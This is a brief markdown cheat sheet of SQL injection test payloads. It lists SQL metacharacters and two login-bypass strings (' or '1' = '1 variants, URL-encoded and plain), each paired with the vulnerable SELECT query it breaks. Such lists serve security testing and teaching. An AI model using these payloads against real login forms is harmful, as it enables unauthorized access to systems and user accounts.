##Payload to test SQL Injection conditions
```
'            - used in SQL as string terminator   
;            - used to end a SQL statement
-- or /**/  - comment delimiters
'AND' or 'OR' - SQL keywords to modify a query
```
## Select query testing 
```
'%20or%20'1'%20=%20'1     --- ' or '1' = '1  - SELECT * FROM Users WHERE Username='$username' AND Password='$password'
'%20or%20'1'%20=%20'1'))/*  --- ' or '1' = '1'))/* - SELECT * FROM Users WHERE ((Username='$username') AND (Password=MD5('$password'))) 
```

